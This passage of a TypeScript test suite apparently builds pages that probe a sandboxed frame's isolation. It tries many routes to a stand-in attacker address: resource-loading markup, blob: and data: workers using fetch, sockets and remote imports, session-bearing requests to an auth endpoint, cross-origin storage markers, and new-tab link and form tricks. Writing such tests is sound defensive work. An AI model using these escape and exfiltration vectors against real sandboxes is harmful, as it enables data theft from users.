    secondDefault: await outcome(() => types.createPolicy("default", { createHTML: (text: string) => text })),
    policyOutsideAddress: String(types.defaultPolicy?.createScriptURL(attacker + "/markup-script-address")).includes(attacker) ? "kept" : "dropped",
    policyBlobAddress: String(types.defaultPolicy?.createScriptURL(blob)) === blob ? "kept" : "dropped",
    scriptFromString: await outcome(() => types.defaultPolicy?.createScript("1")),
    // An XML entity whose text is markup, declared as a general and as a
    // parameter entity.
    entity: await outcome(() =>
      new DOMParser().parseFromString(
        '<!DOCTYPE r [<!ENTITY e "&#60;' + tag + " xmlns='" + XHTML + "'/&#62;\\">]><r>&e;</r>",
        "text/xml"
      )
    ),
    parameterEntity: await outcome(() =>
      new DOMParser().parseFromString(
        '<!DOCTYPE r [<!ENTITY % p "x"><!ENtity e "y">]><r/>',
        "text/xml"
      )
    ),
    // Markup in a blob, read as a document: no request, so no parser.
    blobAsDocument: await outcome(async () => {
      const request = new XMLHttpRequest();
      request.responseType = "document";
      request.open("GET", blob);
      const done = settled(request, "load", "error");
      request.send();
      await done;
      if (request.responseXML !== null) {
        holder.append(document.adoptNode(request.responseXML.documentElement));
      }
    }),
    blobFetch: await outcome(async () => await fetch(blob)),
  };
};

/**
 * Markup the frame lets through, asking for the attacker's address every
 * way one can: no request may reach it. Settles on its own signals, no
 * clock: each image's load or error, styles and layout worked out, fonts
 * ready, then two frames drawn. The test then counts what the listener
 * took once it hears a marker asked after that.
 */
const loads = async (holder: HTMLElement): Promise<void> => {
  const to = (marker: string): string => attacker + "/markup-" + marker;
  Reflect.set(
    holder,
    inner,
    [
      '<img alt="" src="' + to("img") + '">',
      '<img alt="" srcset="' + to("srcset") + ' 1x">',
      '<picture><source srcset="' + to("picture") + '"><img alt=""></picture>',
      '<video src="' + to("video") + '"></video>',
      '<video poster="' + to("poster") + '"></video>',
      '<audio src="' + to("audio") + '"></audio>',
      '<video><source src="' + to("source") + '"><track default src="' + to("track") + '"></video>',
      '<input type="image" alt="" src="' + to("input") + '">',
      '<svg><image href="' + to("svg-image") + '"></image></svg>',
      '<svg><filter id="f"><feImage href="' + to("fe-image") + '"></feImage></filter><rect filter="url(#f)" width="9" height="9"></rect></svg>',
      '<svg><use href="' + to("use") + '#a"></use></svg>',
      '<svg><script href="' + to("svg-script") + '"></script></svg>',
      "<" + sty + ">@import url(" + to("import") + ");</" + sty + ">",
      "<" + sty + ">@font-face{font-family:m;src:url(" + to("font") + ")}p{font-family:m;background-image:url(" + to("background") + ")}</" + sty + "><p>m</p>",
      "<div " + sty + '="background-image:url(' + to("inline") + ')">m</div>',
      '<table background="' + to("table") + '"><tr><td>m</td></tr></table>',
      '<a href="' + to("top") + '" target="_top" ping="' + to("ping") + '">m</a>',
      '<svg><a href="' + to("svg-link") + '" target="_top"><text>m</text></a></svg>',
    ].join("")
  );
  // A script the parser makes from a fragment runs once inserted.
  holder.append(document.createRange().createContextualFragment('<script src="' + to("script") + '"></script>'));
  // An XML stylesheet and a document type at the attacker's address.
  adoptRoot(holder, new DOMParser().parseFromString('<?xml-stylesheet type="text/xsl" href="' + to("xsl") + '"?><r/>', "text/xml"));
  adoptRoot(holder, new DOMParser().parseFromString('<!DOCTYPE r SYSTEM "' + to("dtd") + '"><r/>', "text/xml"));
  // A form's post is the posting page's to try: it takes the frame's
  // document with it in Chromium.
  const targets = holder.querySelectorAll("button, a");
  for (let at = 0; at < targets.length; at += 1) {
    targets.item(at)?.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
  }
  const images = holder.querySelectorAll("img, input");
  await Promise.all(
    Array.from({ length: images.length }, async (_, at) => {
      const image = images.item(at) as HTMLImageElement;
      if (!image.complete) {
        await new Promise((resolve) => {
          image.addEventListener("load", resolve);
          image.addEventListener("error", resolve);
        });
      }
    })
  );
  // Styles and layout worked out now, which asks for what they name.
  holder.dataset.laidOut = String(holder.getBoundingClientRect().height + getComputedStyle(holder).backgroundImage.length);
  await document.fonts.ready;
  await new Promise((resolve) => requestAnimationFrame(() => requestAnimationFrame(resolve)));
};

const Markup = () => {
  const [outcome, setOutcome] = useState("");
  useEffect(() => {
    const holder = document.createElement("div");
    const host = document.createElement("div");
    document.body.append(holder, host);
    const shadow = host.attachShadow({ mode: "open" });
    void (async () => {
      const tried = { matrix: matrix(holder, shadow), fuzz: fuzz(), singles: await singles(holder) };
      await loads(holder);
      setOutcome(JSON.stringify({ ...tried, windows: window.length }));
    })();
  }, []);
  return (
    <main>
      <h1>Markup</h1>
      <output aria-label="Markup">{outcome}</output>
    </main>
  );
};
export const Route = createFileRoute("/")({ component: Markup });
`;

/**
 * Starts a worker every way a page can (classic and module, from `blob:`
 * and `data:`, and from a network address, which an opaque origin never
 * starts), each trying to reach out from inside: the attacker by fetch,
 * XHR, a socket and an event stream; core with the person's session;
 * eval; a script or module from a string or the attacker's address,
 * with a Trusted Types policy of its own too; a worker of its own;
 * storage; WebRTC; the page's document and windows. And WebAssembly, in
 * the worker and the page: it compiles and runs, and changes none of
 * that. Says what each did.
 */
const workersPage = (
  attacker: string,
  transport: string
): string => `import { createFileRoute } from "@tanstack/react-router";
import { useEffect, useState } from "react";

const attacker = "${attacker}";
/** WebTransport to the stand-in TURN server's UDP port: QUIC, which no packet may reach. */
const transport = "${transport}";
/** A WebAssembly module of one function, add. */
const wasm = [
  0, 97, 115, 109, 1, 0, 0, 0, 1, 7, 1, 96, 2, 127, 127, 1, 127, 3, 2, 1, 0, 7, 7, 1, 3, 97, 100, 100, 0, 0, 10, 9, 1, 7,
  0, 32, 0, 32, 1, 106, 11,
];

/**
 * What runs inside each worker: its own source, sent as the worker's,
 * so it reads nothing of this module's.
 */
const inside = async (outside: string, core: string, moduleBytes: number[], quic: string): Promise<void> => {
  const scope = globalThis as unknown as Record<string, unknown>;
  const out: Record<string, string> = {};
  const tried = async (name: string, run: () => unknown): Promise<void> => {
    try {
      await run();
      out[name] = "allowed";
    } catch {
      out[name] = "refused";
    }
  };
  const settled = async (target: EventTarget, through: string, stopped: string): Promise<void> =>
    await new Promise<void>((resolve, reject) => {
      target.addEventListener(through, () => resolve());
      target.addEventListener(stopped, () => reject(new Error(stopped)));
    });
  const call = (name: string, args: unknown[]): unknown =>
    Reflect.apply(Reflect.get(scope, name) as (...args: unknown[]) => unknown, scope, args);
  out.origin = String(scope.origin);
  out.reach = ["document", "parent", "top", "opener", "localStorage", "RTCPeerConnection"]
    .map((name) => typeof scope[name])
    .join(",");
  await tried("fetch", async () => await fetch(outside + "/worker-fetch"));
  await tried("fetchCore", async () => await fetch(core + "/api/auth/get-session"));
  await tried("request", async () => {
    const request = new XMLHttpRequest();
    request.open("GET", outside + "/worker-request");
    const done = settled(request, "load", "error");
    request.send();
    await done;
  });
  await tried("socket", async () => await settled(new WebSocket(outside.replace("http", "ws") + "/worker-socket"), "open", "error"));
  await tried("events", async () => await settled(new EventSource(outside + "/worker-events"), "open", "error"));
  out.webTransport =
    typeof scope.WebTransport === "function"
      ? await (async () => {
          try {
            await (new (scope.WebTransport as new (url: string) => { ready: Promise<void> })(quic)).ready;
            return "allowed";
          } catch {
            return "refused";
          }
        })()
      : "absent";
  await tried("eval", () => (0, eval)("1"));
  await tried("function", () => new Function("return 1")());
  await tried("importScripts", () => call("importScripts", ["data:text/javascript,1"]));
  await tried("dataImport", async () => await call("dynamicImport", ["data:text/javascript,export default 1"]));
  await tried("nestedWorker", () => new Worker(URL.createObjectURL(new Blob(["1"], { type: "text/javascript" }))));
  await tried("indexedDB", async () => await settled(indexedDB.open("probe"), "success", "error"));
  await tried("caches", async () => await caches.keys());
  await tried("storage", async () => await navigator.storage.getDirectory());
  // A policy of the worker's own, which its realm may make: the frame's
  // policy still decides what runs.
  try {
    (scope.trustedTypes as { createPolicy: (name: string, rules: object) => unknown }).createPolicy("default", {
      createScriptURL: (address: string) => address,
      createScript: (code: string) => code,
    });
  } catch {
    // None to make.
  }
  await tried("outsideScript", () => call("importScripts", [outside + "/worker-script"]));
  await tried("outsideImport", async () => await call("dynamicImport", [outside + "/worker-import"]));
  await tried("evalWithPolicy", () => (0, eval)("1"));
  const { instance } = await WebAssembly.instantiate(new Uint8Array(moduleBytes));
  out.wasm = String((instance.exports.add as (left: number, right: number) => number)(1, 2));
  call("postMessage", [out]);
};

// A module's import() is written out as text: the compiler takes one only
// of a module named in quotes.
const source = "globalThis.dynamicImport = (address) => import(address);\\n(" + inside.toString() + ")(" + [attacker, location.origin, wasm, transport].map((value) => JSON.stringify(value)).join(",") + ");";

/** What a worker answered, or why it didn't. */
const started = async (start: () => Worker): Promise<unknown> => {
  let worker: Worker;
  try {
    worker = start();
  } catch {
    return "refused";
  }
  return await new Promise((resolve) => {
    worker.addEventListener("message", (event) => resolve(event.data));
    worker.addEventListener("error", () => resolve("never started"));
    setTimeout(() => resolve("no answer"), 15_000);
  });
};

/**
 * What a shared worker answered on its port, or why it didn't: one the
 * frame's policy lets start answers whatever it is sent, and fetches the
 * attacker's address as it does.
 */
const sharedStarted = async (start: () => SharedWorker): Promise<unknown> => {
  let shared: SharedWorker;
  try {
    shared = start();
  } catch {
    return "refused";
  }
  return await new Promise((resolve) => {
    shared.port.addEventListener("message", (event) => resolve(event.data));
    shared.addEventListener("error", () => resolve("never started"));
    shared.port.start();
    // A port takes what to transfer, not a target origin.
    shared.port.postMessage("asked", []);
  });
};
const sharedSource =
  "onconnect = (event) => { fetch(" +
  JSON.stringify(attacker + "/worker-shared") +
  ").catch(() => undefined); event.ports[0].onmessage = (message) => event.ports[0].postMessage(message.data); };";

const attempt = async (run: () => unknown): Promise<string> => {
  try {
    const result = await run();
    return typeof result === "number" ? String(result) : "allowed";
  } catch {
    return "refused";
  }
};

const run = async (): Promise<Record<string, unknown>> => {
  const data = "data:text/javascript," + encodeURIComponent(source);
  const blob = (): string => URL.createObjectURL(new Blob([source], { type: "text/javascript" }));
  const bytes = new Uint8Array(wasm);
  const add = (instance: WebAssembly.Instance): number =>
    (instance.exports.add as (left: number, right: number) => number)(2, 3);
  return {
    classicData: await started(() => new Worker(data)),
    moduleData: await started(() => new Worker(data, { type: "module" })),
    classicBlob: await started(() => new Worker(blob())),
    moduleBlob: await started(() => new Worker(blob(), { type: "module" })),
    // The frame's own address: an opaque origin starts no worker from the network.
    network: await started(() => new Worker(location.href)),
    // A module worker importing the attacker's module: worker-src refuses it.
    staticImport: await started(
      () =>
        new Worker("data:text/javascript," + encodeURIComponent('import "' + attacker + '/worker-static"; postMessage("ran");'), {
          type: "module",
        })
    ),
    // Shared workers, which the same policy and gate start, or don't.
    shared: {
      classicData: await sharedStarted(() => new SharedWorker("data:text/javascript," + encodeURIComponent(sharedSource))),
      moduleData: await sharedStarted(
        () => new SharedWorker("data:text/javascript," + encodeURIComponent(sharedSource), { type: "module" })
      ),
      classicBlob: await sharedStarted(
        () => new SharedWorker(URL.createObjectURL(new Blob([sharedSource], { type: "text/javascript" })))
      ),
      moduleBlob: await sharedStarted(
        () => new SharedWorker(URL.createObjectURL(new Blob([sharedSource], { type: "text/javascript" })), { type: "module" })
      ),
    },
    page: {
      module: await attempt(() => add(new WebAssembly.Instance(new WebAssembly.Module(bytes)))),
      instantiated: await attempt(async () => add((await WebAssembly.instantiate(bytes)).instance)),
      streamed: await attempt(async () => await WebAssembly.compileStreaming(fetch(attacker + "/wasm-streamed"))),
      eval: await attempt(() => (0, eval)("1")),
      function: await attempt(() => new Function("return 1")()),
      peer: typeof Reflect.get(window, "RTCPeerConnection"),
      webTransport:
        typeof Reflect.get(window, "WebTransport") === "function"
          ? await attempt(async () => await new WebTransport(transport).ready)
          : "absent",
    },
  };
};

const Workers = () => {
  const [outcome, setOutcome] = useState("");
  useEffect(() => {
    void run().then((results) => {
      setOutcome(JSON.stringify(results));
    });
  }, []);
  return (
    <main>
      <h1>Workers</h1>
      <output aria-label="Workers">{outcome}</output>
    </main>
  );
};
export const Route = createFileRoute("/")({ component: Workers });
`;

/**
 * Draws as popular chart, component and diagram libraries do in the
 * browser, each through the sink they write with: a chart's box emptied
 * and its tooltip written as markup (echarts), styles written into a
 * \`<style>\` as markup (antd's CSS-in-JS), an SVG chart parsed as XML and
 * its icons as markup (plotly), and a diagram's SVG, with its own styles
 * and HTML labels, written as markup (mermaid). Says what each drew.
 */
const drawnPage = `import { createFileRoute } from "@tanstack/react-router";
import { useEffect, useState } from "react";

const unread = (...parts: string[]): string => parts.join("");
const inner = unread("inner", "HTML");
const sty = unread("sty", "le");
const SVG = "http://www.w3.org/2000/svg";

const drawn = (run: () => string): string => {
  try {
    return run();
  } catch (error) {
    return "failed: " + (error instanceof Error ? error.name : "thrown");
  }
};

const draw = (host: HTMLElement): Record<string, string> => {
  const box = (): HTMLElement => {
    const made = document.createElement("div");
    host.append(made);
    return made;
  };
  return {
    chartTooltip: drawn(() => {
      const chart = box();
      Reflect.set(chart, inner, "");
      chart.append(document.createElement("canvas"));
      const tooltip = box();
      Reflect.set(
        tooltip,
        inner,
        '<div ' + sty + '="margin:0"><span ' + sty + '="display:inline-block;width:10px;height:10px"></span><span>Mon</span><span ' + sty + '="float:right">120</span></div>'
      );
      return tooltip.querySelectorAll("span").length + " spans";
    }),
    componentStyles: drawn(() => {
      const styles = document.createElement(sty);
      Reflect.set(styles, inner, "[data-drawn]>span{color:rgb(1, 2, 3)}");
      host.append(styles);
      const button = box();
      button.dataset.drawn = "";
      const label = document.createElement("span");
      label.textContent = "Save";
      button.append(label);
      return getComputedStyle(label).color;
    }),
    svgChart: drawn(() => {
      const parsed = new DOMParser().parseFromString(
        '<svg xmlns="' + SVG + '" width="90" height="50"><g class="bars"><path d="M0,50V10H20V50Z"/><path d="M30,50V20H50V50Z"/><path d="M60,50V30H80V50Z"/></g></svg>',
        "image/svg+xml"
      );
      const chart = box();
      chart.append(document.importNode(parsed.documentElement, true));
      const icons = box();
      Reflect.set(icons, inner, '<svg viewBox="0 0 10 10"><path d="M0,0L10,10"></path></svg>');
      return chart.querySelectorAll("path").length + " bars, " + icons.querySelectorAll("path").length + " icon";
    }),
    diagram: drawn(() => {
      const diagram = box();
      Reflect.set(
        diagram,
        inner,
        '<svg xmlns="' + SVG + '" id="drawn-diagram" viewBox="0 0 100 50"><' + sty + '>#drawn-diagram .node rect{fill:rgb(4, 5, 6)}</' + sty + '><g class="node"><rect width="40" height="20"></rect><foreignObject width="40" height="20"><div xmlns="http://www.w3.org/1999/xhtml"><span class="nodeLabel">Start</span></div></foreignObject></g><path marker-end="url(#drawn-arrow)" d="M40,10L60,10"></path><defs><marker id="drawn-arrow"><path d="M0,0L10,5L0,10z"></path></marker></defs></svg>'
      );
      const rect = diagram.querySelector("rect");
      return (diagram.querySelector(".nodeLabel")?.textContent ?? "no label") + ", " + (rect === null ? "no node" : getComputedStyle(rect).fill);
    }),
  };
};

const Drawn = () => {
  const [outcome, setOutcome] = useState("");
  useEffect(() => {
    const host = document.createElement("div");
    document.body.append(host);
    setOutcome(JSON.stringify(draw(host)));
  }, []);
  return (
    <main>
      <h1>Drawn</h1>
      <output aria-label="Drawn">{outcome}</output>
    </main>
  );
};
export const Route = createFileRoute("/")({ component: Drawn });
`;

/**
 * Starts a classic worker from `data:` and one from `blob:`, each of
 * which writes a made-up marker into every store a worker may reach
 * (Cache Storage, IndexedDB, the origin private file system) and holds a
 * Web Lock, or, reading, looks for what another App's worker left
 * there. Says what each found.
 */
const storingPage = (
  role: "write" | "read"
): string => `import { createFileRoute } from "@tanstack/react-router";
import { useEffect, useState } from "react";

/** What runs inside each worker: its own source, sent as the worker's. */
const inside = async (role: string): Promise<void> => {
  const scope = globalThis as unknown as Record<string, unknown>;
  const marker = "fictional-marker-7f3a";
  const out: Record<string, string> = {};
  const tried = async (name: string, run: () => Promise<string>): Promise<void> => {
    try {
      out[name] = await run();
    } catch {
      out[name] = "refused";
    }
  };
  const opened = async (): Promise<IDBDatabase> =>
    await new Promise((resolve, reject) => {
      const asked = indexedDB.open("grasp-left", 1);
      asked.addEventListener("upgradeneeded", () => asked.result.createObjectStore("left"));
      asked.addEventListener("success", () => resolve(asked.result));
      asked.addEventListener("error", () => reject(asked.error));
    });
  if (role === "write") {
    await tried("caches", async () => {
      await (await caches.open("grasp-left")).put("https://left.invalid/", new Response(marker));
      return "wrote";
    });
    await tried("indexedDB", async () => {
      const stored = (await opened()).transaction("left", "readwrite");
      stored.objectStore("left").put(marker, "left");
      await new Promise((resolve, reject) => {
        stored.addEventListener("complete", resolve);
        stored.addEventListener("error", reject);
      });
      return "wrote";
    });
    await tried("files", async () => {
      const file = await (await navigator.storage.getDirectory()).getFileHandle("grasp-left", { create: true });
      const writing = await file.createWritable();
      await writing.write(marker);
      await writing.close();
      return "wrote";
    });
    await tried(
      "locks",
      async () =>
        await new Promise((resolve, reject) => {
          navigator.locks
            .request("grasp-left", async () => {
              resolve("held");
              await new Promise(() => undefined);
            })
            .catch(reject);
        })
    );
  } else {
    await tried("caches", async () => {
      const found = await (await caches.open("grasp-left")).match("https://left.invalid/");
      return found === undefined ? "nothing" : await found.text();
    });
    await tried("indexedDB", async () => {
      const asked = (await opened()).transaction("left").objectStore("left").get("left");
      return await new Promise((resolve, reject) => {
        asked.addEventListener("success", () => resolve(typeof asked.result === "string" ? asked.result : "nothing"));
        asked.addEventListener("error", reject);
      });
    });
    await tried("files", async () => {
      const directory = await navigator.storage.getDirectory();
      try {
        return await (await (await directory.getFileHandle("grasp-left")).getFile()).text();
      } catch {
        return "nothing";
      }
    });
    await tried("locks", async () => {
      const { held = [] } = await navigator.locks.query();
      return held.some((lock) => lock.name === "grasp-left") ? "held elsewhere" : "nothing";
    });
  }
  Reflect.apply(Reflect.get(scope, "postMessage") as (message: unknown) => void, scope, [out]);
};

const source = "(" + inside.toString() + ")(" + JSON.stringify("${role}") + ");";

/** What a worker answered, or why it didn't. */
const started = async (start: () => Worker): Promise<unknown> => {
  let worker: Worker;
  try {
    worker = start();
  } catch {
    return "refused";
  }
  return await new Promise((resolve) => {
    worker.addEventListener("message", (event) => resolve(event.data));
    worker.addEventListener("error", () => resolve("never started"));
  });
};

/**
 * What a shared worker of one name, from one data: address, holds:
 * it keeps the last marker it was sent, and answers with it, so another
 * App's page connecting to the same one would read it. Or why it didn't
 * start.
 */
const sharedHolds = async (sent: string): Promise<unknown> => {
  const keeper =
    'let kept = "nothing"; onconnect = (event) => { const port = event.ports[0]; port.onmessage = (message) => { if (message.data !== "read") { kept = message.data; } port.postMessage(kept); }; };';
  let shared: SharedWorker;
  try {
    shared = new SharedWorker("data:text/javascript," + encodeURIComponent(keeper), { name: "grasp-left" });
  } catch {
    return "refused";
  }
  return await new Promise((resolve) => {
    shared.port.addEventListener("message", (event) => resolve(event.data));
    shared.addEventListener("error", () => resolve("never started"));
    shared.port.start();
    // A port takes what to transfer, not a target origin.
    shared.port.postMessage(sent, []);
  });
};

const Storing = () => {
  const [outcome, setOutcome] = useState("");
  useEffect(() => {
    void (async () => {
      const data = await started(() => new Worker("data:text/javascript," + encodeURIComponent(source)));
      const blob = await started(() => new Worker(URL.createObjectURL(new Blob([source], { type: "text/javascript" }))));
      const shared = await sharedHolds(${JSON.stringify(role === "write" ? "fictional-marker-7f3a" : "read")});
      setOutcome(JSON.stringify({ data, blob, shared }));
    })();
  }, []);
  return (
    <main>
      <h1>Storing</h1>
      <output aria-label="Stored">{outcome}</output>
    </main>
  );
};
export const Route = createFileRoute("/")({ component: Storing });
`;

/**
 * Links and forms aimed at a new tab, at the attacker's address, which a
 * sandboxed frame never opens, but WebKit looked up and connected to.
 * The test clicks those it shows every way a person can; the page clicks
 * the rest itself: made by script, dispatched (cancelable or not), in
 * shadow roots, with a `<base>` that sets the target, and with the
 * target, address or base changed while the click is on its way, past
 * listeners that stop it or say it wasn't cancelled. Says what each
 * attempt did, and what its own link's listener saw of a click. MathML
 * and SVG `use` copies of links are there too, form controls clicked
 * with a modifier held, and links to parts of the page.
 */
const newTabPage = (
  attacker: string
): string => `import { createFileRoute } from "@tanstack/react-router";
import { useEffect, useRef, useState } from "react";

const attacker = "${attacker}";
const to = (marker: string): string => attacker + "/new-tab-" + marker;
const inner = "inner" + "HTML";
const box = encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="160" height="32"><rect width="160" height="32" fill="gray"/></svg>');

/** A link to a new tab at the attacker's \`marker\`, in \`parent\`. */
const linkIn = (parent: ParentNode, marker: string, target: string | null = "_blank"): HTMLAnchorElement => {
  const made = document.createElement("a");
  made.href = to(marker);
  if (target !== null) {
    made.setAttribute("target", target);
  }
  made.textContent = marker;
  parent.append(made);
  return made;
};

/** A link in a shadow root of \`mode\`, under a host in \`parent\`. */
const shadowLink = (parent: ParentNode, mode: "open" | "closed", label: string): HTMLAnchorElement => {
  const host = document.createElement("div");
  host.setAttribute("role", "group");
  host.setAttribute("aria-label", label);
  parent.append(host);
  return linkIn(host.attachShadow({ mode }), label.replaceAll(" ", "-"));
};

const tries = (holder: HTMLElement): Record<string, string> => {
  const tried: Record<string, string> = {};
  const attempt = (name: string, run: () => unknown): void => {
    try {
      const said = run();
      tried[name] = typeof said === "string" ? said : "done";
    } catch (error) {
      tried[name] = "refused: " + (error instanceof Error ? error.name : "thrown");
    }
  };
  attempt("click", () => linkIn(holder, "click").click());
  attempt("dispatched", () => {
    linkIn(holder, "dispatched").dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true }));
  });
  // Clicks the frame's listeners couldn't cancel: no listener can, or
  // they never reach the window (a link not in the document, which
  // WebKit follows too, or a click kept inside a shadow root). Never
  // dispatched, and answered as the browser would.
  const notDispatched = (made: Element, send: () => unknown): string => {
    let heard = "not dispatched";
    made.addEventListener("click", () => {
      heard = "heard";
    });
    made.addEventListener("auxclick", () => {
      heard = "heard";
    });
    return String(send()) + ", " + heard;
  };
  attempt("dispatchedUncancelable", () => {
    const made = linkIn(holder, "dispatched-uncancelable");
    return notDispatched(made, () => made.dispatchEvent(new MouseEvent("click", { bubbles: true })));
  });
  attempt("auxclick", () => {
    linkIn(holder, "auxclick").dispatchEvent(new MouseEvent("auxclick", { bubbles: true, cancelable: true, button: 1 }));
  });
  attempt("auxclickUncancelable", () => {
    const made = linkIn(holder, "auxclick-uncancelable");
    return notDispatched(made, () => made.dispatchEvent(new MouseEvent("auxclick", { bubbles: true, button: 1 })));
  });
  attempt("uncancelableInsideLink", () => {
    const host = document.createElement("div");
    holder.append(host);
    const root = host.attachShadow({ mode: "closed" });
    Reflect.set(root, inner, '<a href="' + to("slotted") + '" target="_blank"><slot></slot></a>');
    const slotted = document.createElement("span");
    host.append(slotted);
    return notDispatched(slotted, () => slotted.dispatchEvent(new MouseEvent("click", { bubbles: true, composed: true })));
  });
  attempt("notInDocument", () => {
    const made = document.createElement("a");
    made.href = to("not-in-document");
    made.target = "_blank";
    return notDispatched(made, () => made.click());
  });
  // As a chart library's "save as image" sends it.
  attempt("notInDocumentDispatched", () => {
    const made = document.createElement("a");
    made.href = to("not-in-document-dispatched");
    made.download = "chart.png";
    return notDispatched(made, () => made.dispatchEvent(new MouseEvent("click", { view: window, bubbles: true, cancelable: false })));
  });
  attempt("mathNotInDocument", () => {
    const made = document.createElementNS("http://www.w3.org/1998/Math/MathML", "mi");
    made.setAttribute("href", to("math-not-in-document"));
    return notDispatched(made, () => made.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true, metaKey: true, ctrlKey: true })));
  });
  attempt("keptInShadowRoot", () => {
    const host = document.createElement("div");
    holder.append(host);
    const made = linkIn(host.attachShadow({ mode: "open" }), "kept-in-shadow-root");
    return notDispatched(made, () => made.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true, composed: false })));
  });
  // Any other element still takes a click no listener can cancel.
  attempt("uncancelableElsewhere", () => {
    const button = document.createElement("button");
    holder.append(button);
    return notDispatched(button, () => button.dispatchEvent(new MouseEvent("click", { bubbles: true })));
  });
  // A MathML link and an element with an address, clicked by script with
  // a modifier held.
  attempt("mathDispatched", () => {
    const made = document.createElementNS("http://www.w3.org/1998/Math/MathML", "mi");
    made.setAttribute("href", to("math-dispatched"));
    made.textContent = "x";
    holder.append(made);
    made.dispatchEvent(new MouseEvent("click", { bubbles: true, cancelable: true, composed: true, metaKey: true, ctrlKey: true, shiftKey: true }));
  });
  attempt("area", () => {
    const map = document.createElement("map");
    holder.append(map);
    Reflect.set(map, inner, '<area shape="rect" coords="0,0,9,9" href="' + to("area-click") + '" target="_blank">');
    map.querySelector("area")?.click();
  });
  attempt("form", () => {
    const form = document.createElement("form");
    holder.append(form);
    Reflect.set(form, inner, '<input name="m" value="m">');
    form.action = to("form-submit");
    form.target = "_blank";
    form.submit();
  });
  attempt("closedShadow", () => shadowLink(holder, "closed", "closed by script").click());
  attempt("nestedClosedShadow", () => {
    const host = document.createElement("div");
    holder.append(host);
    shadowLink(host.attachShadow({ mode: "closed" }), "closed", "nested closed").click();
  });
  // A base element that sets every link's target, made by script (markup
  // naming one is refused): for a link with no target, and one whose
  // target is empty. And a target that reads as \`_blank\` to the browser.
  attempt("baseTarget", () => {
    const base = document.createElement("base");
    base.setAttribute("target", "_blank");
    document.head.append(base);
    try {
      linkIn(holder, "base-none", null).click();
      linkIn(holder, "base-empty", "").click();
    } finally {
      base.remove();
    }
  });
  attempt("danglingTarget", () => linkIn(holder, "dangling-target", "x\\n<").click());
  // Changed while the click is on its way, after the frame's own listener.
  attempt("targetChanged", () => {
    const made = linkIn(holder, "target-changed", null);
    made.addEventListener("click", () => made.setAttribute("target", "_blank"));
    made.click();
  });
  attempt("targetChangedAtWindow", () => {
    const made = linkIn(holder, "target-changed-at-window", "_self");
    const change = (): void => {
      made.target = "_blank";
    };
    addEventListener("click", change);
    try {
      made.click();
    } finally {
      removeEventListener("click", change);
    }
  });
  attempt("baseAdded", () => {
    const made = linkIn(holder, "base-added", null);
    const base = document.createElement("base");
    made.addEventListener("click", () => {
      base.target = "_blank";
      document.head.append(base);
    });
    try {
      made.click();
    } finally {
      base.remove();
    }
  });
  attempt("addressChanged", () => {
    const made = document.createElement("a");
    made.href = "#here";
    made.target = "_blank";
    made.addEventListener("click", () => {
      made.href = to("address-changed");
    });
    holder.append(made);
    made.click();
  });
  // Listeners of the page's own that stop the click, before and around
  // the frame's, say it wasn't cancelled, send it again or take its link
  // away.
  attempt("stopped", () => {
    const stop = (event: Event): void => event.stopImmediatePropagation();
    addEventListener("click", stop, true);
    document.addEventListener("click", stop, true);
    try {
      linkIn(holder, "stopped").click();
    } finally {
      removeEventListener("click", stop, true);
      document.removeEventListener("click", stop, true);
    }
  });
  attempt("notCancelled", () => {
    const made = linkIn(holder, "not-cancelled");
    made.addEventListener("click", (event) => {
      event.returnValue = true;
    });
    made.click();
  });
  attempt("dispatchedAgain", () => {
    const made = linkIn(holder, "dispatched-again");
    let again = true;
    made.addEventListener("click", (event) => {
      if (again) {
        again = false;
        queueMicrotask(() => made.dispatchEvent(event));
      }
    });
    made.click();
  });
  attempt("removed", () => {
    const made = linkIn(holder, "removed");
    made.addEventListener("click", () => made.remove());
    made.click();
  });
  // A link the page handles itself, as a router's does: its listener
  // sees the click as not cancelled, and then its own cancelling.
  attempt("ownLink", () => {
    const made = linkIn(holder, "own-link", null);
    let seen = "not heard";
    made.addEventListener("click", (event) => {
      const before = event.defaultPrevented;
      event.preventDefault();
      seen = "cancelled before: " + before + ", after: " + event.defaultPrevented;
    });
    made.click();
    return seen;
  });
  // A shadow root asked for closed is open, so the frame sees into it,
  // and markup can't declare one.
  attempt("closedRoot", () => document.createElement("div").attachShadow({ mode: "closed" }).mode);
  attempt("declaredShadowRoot", () => {
    document.createElement("div").setHTMLUnsafe('<div><template shadowrootmode="closed"><a href="' + to("declared") + '" target="_blank">m</a></template></div>');
  });
  return tried;
};

const NewTab = () => {
  const shown = useRef<HTMLDivElement>(null);
  const [tried, setTried] = useState("");
  useEffect(() => {
    const holder = shown.current;
    if (holder === null) {
      return;
    }
    // What the test clicks: links of each kind, to a new tab, and one to a
    // part of the page.
    Reflect.set(holder, inner, [
      '<p><a href="' + to("link") + '" target="_blank">To a new tab</a></p>',
      '<p><a href="' + to("upper") + '" target="_BLANK">To a NEW tab</a></p>',
      '<p><a href="' + to("no-target") + '">With no target</a></p>',
      '<p><img alt="Image map" usemap="#new-tab" src="data:image/svg+xml,' + box + '"><map name="new-tab"><area alt="Area" shape="rect" coords="0,0,160,32" href="' + to("area") + '" target="_blank"></map></p>',
      '<p><svg width="160" height="32" role="img" aria-label="SVG link"><a href="' + to("svg") + '" target="_blank"><rect width="160" height="32" fill="gray"></rect></a></svg></p>',
      '<form action="' + to("form") + '" target="_blank" method="post"><button>Send to a new tab</button></form>',
      '<p><svg width="300" height="40" role="img" aria-label="Copy of a link"><defs><g id="copied-link"><a href="' + to("copied-link") + '" target="_blank"><rect width="300" height="40"></rect></a></g></defs><use href="#copied-link"></use></svg></p>',
      '<p><svg width="300" height="40" role="img" aria-label="Copy of a link with no target"><defs><g id="copied-plain"><a href="' + to("copied-plain") + '"><rect width="300" height="40"></rect></a></g></defs><use href="#copied-plain"></use></svg></p>',
      '<p><svg width="300" height="40" role="img" aria-label="Copy of an HTML link"><defs><g id="copied-html"><foreignObject width="300" height="40"><a xmlns="http://www.w3.org/1999/xhtml" href="' + to("copied-html") + '" target="_blank" style="display:block;width:300px;height:40px">m</a></foreignObject></g></defs><use href="#copied-html"></use></svg></p>',
      '<p><svg width="300" height="40" role="img" aria-label="Copy of a MathML link"><defs><g id="copied-math"><foreignObject width="300" height="40"><math xmlns="http://www.w3.org/1998/Math/MathML" href="' + to("copied-math") + '" style="font-size:36px"><mi>mmmmmmmm</mi></math></foreignObject></g></defs><use href="#copied-math"></use></svg></p>',
